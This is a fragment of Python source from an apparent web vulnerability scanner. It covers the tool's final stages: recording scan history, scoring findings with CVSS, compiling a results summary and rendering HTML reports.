        record_scan(domain, knowledge.findings, knowledge.attempts)
        diff = diff_scans(domain)
        if diff.get("new_count", 0) > 0:
            cb("history", f"RESCAN: {diff['new_count']} NEW vulns, {diff['fixed_count']} fixed since last scan")
        else:
            cb("history", "Scan recorded to history")
    except Exception as e:
        logger.debug(f"History save: {e}")

    # ═══════════════════════════════════════════════
    # Phase 9b: CVSS SCORING + BUSINESS IMPACT
    # ═══════════════════════════════════════════════
    try:
        from modules.cvss_scorer import score_all_findings
        knowledge.findings = score_all_findings(knowledge.findings)
        cb("cvss", f"CVSS scored {len(knowledge.findings)} findings with vectors + business impact + bounty estimates")
    except Exception as e:
        logger.debug(f"CVSS scoring: {e}")

    # Compile results
    return {
        "domain": domain,
        "total_requests": knowledge.attempts,
        "endpoints_found": len(knowledge.endpoints),
        "parameters_found": len(knowledge.parameters),
        "js_files_analyzed": len(knowledge.js_files),
        "api_endpoints": len(knowledge.api_endpoints),
        "waf": knowledge.waf_detected or "None detected",
        "findings": knowledge.findings,
        "total_findings": len(knowledge.findings),
        "critical": [f for f in knowledge.findings if f["severity"] == "critical"],
        "high": [f for f in knowledge.findings if f["severity"] == "high"],
        "medium": [f for f in knowledge.findings if f["severity"] == "medium"],
        "low": [f for f in knowledge.findings if f["severity"] == "low"],
        "insights": knowledge.insights,
        "reflected_params": len(knowledge.reflected_params),
        "waf_bypasses": knowledge.waf_bypasses,
        "interesting_headers": knowledge.interesting_headers,
        "exploits": exploits,
        "js_recon": js_recon_data,
        "blind_xss": blind_data,
        "wayback": wayback_data,
        "chain_count": chain_count,
        "tech_findings": tech_findings_count,
        "request_log": req_logger.get_stats(),
        "scan_config": scan_config.get("profile", "default"),
    }


def generate_bughunt_report(results: dict, output_dir: str = "output") -> str:
    """Generate a dark-themed HTML report from bug hunt results."""
    template_path = Path(__file__).parent.parent / "templates" / "bughunt_report.html"
    template = Template(template_path.read_text(encoding="utf-8"))

    html = template.render(
        domain=results["domain"],
        timestamp=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        total_requests=results["total_requests"],
        scan_time=f"{results['total_requests']} requests",
        critical_count=len(results.get("critical", [])),
        high_count=len(results.get("high", [])),
        medium_count=len(results.get("medium", [])),
        low_count=len(results.get("low", [])),
        endpoints_count=results["endpoints_found"],
        params_count=results["parameters_found"],
        js_count=results["js_files_analyzed"],
        api_count=results["api_endpoints"],
        reflected_count=results["reflected_params"],
        waf=results["waf"],
        headers=results.get("interesting_headers", {}),
        insights=results.get("insights", []),
        findings=results.get("findings", []),
        waf_bypasses=results.get("waf_bypasses", []),
    )

    out_dir = Path(output_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    safe_name = "".join(c if c.isalnum() else "_" for c in results["domain"])
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    report_path = out_dir / f"bughunt_{safe_name}_{ts}.html"
    report_path.write_text(html, encoding="utf-8")

    # Also generate professional PDF-ready report
    try:
        from modules.pdf_report import generate_pro_report
        pro_path = out_dir / f"report_PRO_{safe_name}_{ts}.html"
        results["timestamp"] = datetime.now().isoformat()
        generate_pro_report(results, str(pro_path))
    except Exception as e:
        logger.debug(f"Pro report: {e}")

    return str(report_path)
